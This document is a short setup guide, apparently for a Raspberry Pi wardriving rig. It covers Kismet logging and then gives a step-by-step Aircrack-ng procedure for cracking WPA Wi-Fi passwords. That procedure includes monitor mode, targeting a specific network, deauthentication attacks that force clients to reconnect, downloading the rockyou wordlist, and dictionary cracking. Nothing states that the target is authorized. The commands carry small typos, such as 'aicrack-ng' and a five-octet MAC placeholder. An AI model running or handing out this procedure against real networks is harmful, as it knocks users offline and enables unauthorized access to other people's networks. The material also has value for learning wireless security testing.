# Using Kismet

The Kismet dump location is /home/pi/kismet/Kismet-%Date%

Kismet should start automatically on boot, but it can also be manually started

`systemctl start kismet`

Shut down Kistmet before working with the log files

`systemctl stop kismet`

Convert the log files from XML to KML (replace Output and netxml filenames appropriately)

`/home/pi/kismet/netxml2kml.py -o Output --kml Kismet-20180829-22-21-44-1.netxml`

Test out Kismet-Heatmap

`gpsxml2png.py /path/to/kismet.gpsxml`

# Using Aircrack-ng

The Aircrack-ng capture location is /home/pi/data-%

Identify the wireless card to use

`ifconfig`

Put the wireless card into monitor mode (replace wlan1 appropriately)

`sudo airmon-ng start wlan1`

This should create a new interface called 'wlan1mon', verified via ifconfig

To view the networks detected use the following. You can also specify a specific channel to watch with the "-c" parameter

`sudo airodump-ng wlan1mon`

It's important to note the BSSID value and Channel of the network to be used

To monitor a particular network use the following (replace bssid and channel appropriately)

`sudo airodump-ng --bssid XX:XX:XX:XX:XX --channel X --write data wlan1mon`

At this point we are waiting for a WPA handshake to occur (will be specified in the top right), to speed this up run the following IN A SEPARATE TERMINAL SESSION (replace the bssid appropriately)

`sudo aireplay-ng --deauth 10 -a XX:XX:XX:XX:XX wlan1mon`

In the first session with airodump-ng still running we should see the WPA handshake

Stop the initial airodump-ng command which is still running (CTRL+C)

Find, download, and extract a word list

`wget http://downloads.skullsecurity.org/passwords/rockyou.txt.bz2`

`bzip2 -d rockyou.txt.bz2`

Some others to consider are https://www.aircrack-ng.org/doku.php?id=faq#where_can_i_find_good_wordlists and https://crackstation.net/buy-crackstation-wordlist-password-cracking-dictionary.htm

Run the following command to attempt to crack the gathered WPA handshake with the extracted wordlist (replace the .cap file and .txt wordlist appropriately)

`sudo aicrack-ng data-01.cap -w ./rockyou.txt -l ./results.txt`

This could take a very long time, be patient as it iterates through the passwords in the wordlist